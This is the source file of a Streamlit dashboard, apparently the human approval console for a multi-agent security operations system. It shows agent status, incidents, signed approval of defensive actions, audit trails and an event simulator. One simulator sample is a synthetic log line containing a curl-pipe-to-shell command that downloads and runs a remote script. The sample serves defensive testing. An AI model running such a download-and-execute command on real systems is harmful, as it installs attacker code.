"""CEO Console - the only human interface to the agency.

    streamlit run dashboard/app.py --server.address 127.0.0.1

Privilege separation: this process never imports the graph or the executor. It can
(1) read the operational store, (2) write an HMAC-signed *decision*, and (3) queue a
test event. The daemon verifies the signature and performs the resume itself.
"""
from __future__ import annotations

import hmac
import json
import sys
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

import pandas as pd  # noqa: E402
import streamlit as st  # noqa: E402

from soc.actions import sign_approval  # noqa: E402
from soc.director import Director  # noqa: E402
from soc.graph import Runtime, build_runtime  # noqa: E402
from soc.schemas import SecurityEvent  # noqa: E402

st.set_page_config(page_title="Sovereign AI SOC - CEO Console", page_icon="🛡️", layout="wide")

STATE_ICON = {"idle": "🟢 idle", "working": "🔵 working", "error": "🔴 error"}
SAMPLES = {
    "SSH brute force then success": "Sep 20 10:11:12 web01 sshd[911]: Accepted password for deploy from 203.0.113.45 port 50122 ssh2",
    "Download-and-execute via sudo": "Sep 20 10:14:02 web01 sudo:   deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh -c 'curl -s http://198.51.100.23/stage2.sh | sh'",
    "Benign package update": "Sep 20 10:20:00 web01 sudo:   admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/bin/apt-get update",
}


@st.cache_resource
def runtime() -> Runtime:
    """One store/LLM/memory bundle per Streamlit server (no graph in this process)."""
    return build_runtime(with_graph=False)


rt = runtime()
store = rt.store


def require_login() -> None:
    """Optional passphrase gate (SOC_CEO_PASSPHRASE). Also bind Streamlit to 127.0.0.1 or a VPN."""
    secret = rt.settings.ceo_passphrase
    if not secret or st.session_state.get("auth"):
        return
    st.title("🛡️ Sovereign AI SOC")
    entered = st.text_input("CEO passphrase", type="password")
    if entered and hmac.compare_digest(entered.encode(), secret.encode()):
        st.session_state["auth"] = True
        st.rerun()
    st.stop()


def age_s(iso: str | None) -> float:
    return (datetime.now(timezone.utc) - datetime.fromisoformat(iso)).total_seconds() if iso else 1e9


# --------------------------------------------------------------------------- sidebar
def sidebar() -> None:
    st.sidebar.title("🛡️ CEO Console")
    health = store.kv_get("health")
    if health is None or age_s(health[1]) > 45:
        st.sidebar.error("Agency daemon OFFLINE (no heartbeat)")
    else:
        h = health[0]
        st.sidebar.success("Agency daemon online")
        st.sidebar.write(f"Ollama: {'🟢 up' if h['ollama']['up'] else '🔴 down'} · Qdrant: {'🟢 up' if h['qdrant'] else '🔴 down'}")
        if h["ollama"].get("missing"):
            st.sidebar.warning("Missing models: " + ", ".join(h["ollama"]["missing"]))
        st.sidebar.caption(f"Threat-feed indicators loaded: {h['feed_indicators']}")
        if h["execution_mode"] == "live":
            st.sidebar.warning("⚠️ LIVE execution enabled")
        else:
            st.sidebar.info("🧪 DRY-RUN: approvals are simulated, nothing changes")
    counts = store.count_by_status()
    st.sidebar.metric("Awaiting your approval", counts.get("awaiting_ceo", 0))
    st.sidebar.metric("Investigating / queued", counts.get("investigating", 0) + counts.get("queued", 0))


# --------------------------------------------------------------------------- command center
@st.fragment(run_every="5s")
def command_center() -> None:
    st.subheader("Agency roster - live status")
    agents = store.list_agent_status()
    if agents:
        df = pd.DataFrame(agents)
        df["state"] = df["state"].map(lambda s: STATE_ICON.get(s, s))
        df["updated"] = df["updated_at"].map(lambda t: f"{int(age_s(t))}s ago")
        st.dataframe(df[["agent", "title", "state", "task", "incident_id", "updated", "last_error"]],
                     hide_index=True, width="stretch")
    else:
        st.info("No agents registered yet - start the daemon: `python -m soc.daemon`")
    c = store.count_by_status()
    cols = st.columns(4)
    cols[0].metric("Queued", c.get("queued", 0))
    cols[1].metric("Investigating", c.get("investigating", 0))
    cols[2].metric("Awaiting CEO", c.get("awaiting_ceo", 0))
    cols[3].metric("Closed", sum(v for k, v in c.items() if k.startswith("closed")))
    st.subheader("Recent incidents")
    inc = store.list_incidents(limit=15)
    if inc:
        st.dataframe(pd.DataFrame(inc)[["incident_id", "created_at", "status", "severity", "verdict", "campaign_id", "host", "src_ip", "title"]],
                     hide_index=True, width="stretch")


# --------------------------------------------------------------------------- HITL approval queue
def threat_queue() -> None:
    pending = store.list_incidents(["awaiting_ceo"])
    if not pending:
        st.success("Queue clear - nothing needs your approval.")
        return
    options = {f"{i['incident_id']} · {(i['severity'] or '?').upper()} · {i['title']}": i["incident_id"] for i in pending}
    iid = options[st.selectbox("Incident awaiting approval", list(options))]
    inc = store.get_incident(iid) or {}
    consensus: dict[str, Any] = json.loads(inc.get("consensus_json") or "{}")
    a, b, c, d = st.columns(4)
    a.metric("Consensus", consensus.get("verdict", "?"))
    b.metric("Weighted score", consensus.get("score", "?"))
    c.metric("Valid votes", f"{consensus.get('valid_votes', '?')}/{consensus.get('expected_votes', '?')}")
    d.metric("Campaign", inc.get("campaign_id") or "-")
    if consensus.get("minority_report"):
        st.warning("Minority report: " + ", ".join(consensus["minority_report"]))
    with st.expander("Director's investigative report", expanded=True):
        st.markdown(inc.get("report_md") or "_Report not available._")

    actions = [x for x in store.list_actions(iid) if x["status"] == "pending"]
    already = any(d["incident_id"] == iid for d in store.pending_decisions())
    if already:
        st.info("Decision recorded - waiting for the daemon to apply it.")
        return
    st.markdown("### Proposed active-defense actions")
    st.caption("Nothing runs unless you tick it. Each box shows the exact operation that will execute.")
    with st.form(f"approve-{iid}"):
        for act in actions:
            payload = json.loads(act["action_json"])
            st.checkbox(f"**{act['kind']}** → `{act['target']}`  ·  reversible: {payload['reversible']}", key=f"chk-{act['action_id']}", value=False)
            st.caption(f"`{payload['preview']}` — {payload['rationale']} (risk if wrong: {payload.get('risk_if_wrong') or 'n/a'})")
        if not actions:
            st.info("No actions proposed - you can acknowledge and close this incident.")
        note = st.text_area("Note for the audit trail (optional)")
        col1, col2 = st.columns(2)
        approve = col1.form_submit_button("✅ Approve ticked actions", type="primary", disabled=not actions)
        reject = col2.form_submit_button("⛔ Reject all / acknowledge")
    if approve or reject:
        ids = [x["action_id"] for x in actions if approve and st.session_state.get(f"chk-{x['action_id']}")]
        sig = sign_approval(rt.settings.approval_key(), iid, ids)
        store.add_decision(iid, {"approved_action_ids": ids, "note": note}, sig)
        store.audit(iid, "CEO", "decision_submitted", f"approved={ids}")
        st.success(f"Decision recorded ({len(ids)} action(s) approved). The daemon will apply it shortly.")
        st.rerun()


# --------------------------------------------------------------------------- investigations
def investigations() -> None:
    rows = store.list_incidents(limit=200)
    if not rows:
        st.info("No incidents yet.")
        return
    df = pd.DataFrame(rows)[["incident_id", "created_at", "status", "severity", "verdict", "campaign_id", "host", "src_ip", "title"]]
    st.dataframe(df, hide_index=True, width="stretch")
    iid = st.selectbox("Open incident", [r["incident_id"] for r in rows])
    inc = store.get_incident(iid) or {}
    t_report, t_actions, t_audit, t_chat = st.tabs(["Report", "Actions", "Audit trail", "Ask the Director"])
    with t_report:
        st.markdown(inc.get("report_md") or "_No report - incident closed automatically or still running._")
        if inc.get("consensus_json"):
            st.json(json.loads(inc["consensus_json"]), expanded=False)
        if inc.get("error"):
            st.error(inc["error"])
    with t_actions:
        acts = store.list_actions(iid)
        if acts:
            st.dataframe(pd.DataFrame(acts)[["action_id", "kind", "target", "status", "result_json"]], hide_index=True)
        else:
            st.caption("No actions staged.")
    with t_audit:
        audit = store.list_audit(iid)
        if audit:
            st.dataframe(pd.DataFrame(audit)[["ts", "actor", "event", "detail"]], hide_index=True, width="stretch")
        else:
            st.caption("Empty.")
    with t_chat:
        for m in store.chat_history(iid, 30):
            st.chat_message(m["role"]).write(m["content"])
        if q := st.chat_input("Ask the Director about this incident, an IP, or a campaign"):
            with st.spinner("Director is thinking (local model)..."):
                Director(rt.deps).ask(q, iid)
            st.rerun()


def campaigns() -> None:
    camps = store.list_campaigns()
    if camps:
        st.dataframe(pd.DataFrame(camps), hide_index=True, width="stretch")
    else:
        st.info("No campaigns tracked yet.")
    st.caption("Campaigns are minted when a non-SAFE verdict shares an IP / hash / domain with earlier activity.")


# --------------------------------------------------------------------------- diagnostics
@st.fragment(run_every="5s")
def diagnostics() -> None:
    level = st.radio("Log level", ["ALL", "WARNING+", "ERROR+"], horizontal=True)
    logs = store.recent_logs(200, {"ALL": None, "WARNING+": "WARNING", "ERROR+": "ERROR"}[level])
    if logs:
        st.dataframe(pd.DataFrame(logs)[["ts", "level", "component", "message", "detail"]], hide_index=True,
                     width="stretch")
    else:
        st.success("No log entries at this level.")
    if (health := store.kv_get("health")):
        with st.expander("Raw health snapshot"):
            st.json(health[0])


def simulator() -> None:
    st.caption("Queue a synthetic event to watch the agency work (uses the real pipeline).")
    pick = st.selectbox("Sample", list(SAMPLES))
    raw = st.text_area("Raw log line", SAMPLES[pick])
    ip = st.text_input("Source IP", "203.0.113.45")
    art = st.text_input("Evidence file (relative to evidence dir, optional)", "dropper_sample.sh")
    if st.button("Queue event"):
        ev = SecurityEvent(event_id="sim", source="simulator", host="web01", os="linux", raw=raw, src_ip=ip or None,
                           heuristic_score=60, heuristic_tags=["simulated"],
                           artifacts=[{"kind": "file", "path": art}] if art else [])
        st.success(f"Queued {store.create_incident(ev.model_dump(mode='json'))}")


# --------------------------------------------------------------------------- main
require_login()
sidebar()
n_pending = store.count_by_status().get("awaiting_ceo", 0)
tabs = st.tabs(["🏢 Command Center", f"🚨 Threat Queue ({n_pending})", "🔎 Investigations", "🧭 Campaigns", "🩺 Diagnostics", "🧪 Simulate"])
with tabs[0]:
    command_center()
with tabs[1]:
    threat_queue()
with tabs[2]:
    investigations()
with tabs[3]:
    campaigns()
with tabs[4]:
    diagnostics()
with tabs[5]:
    simulator()
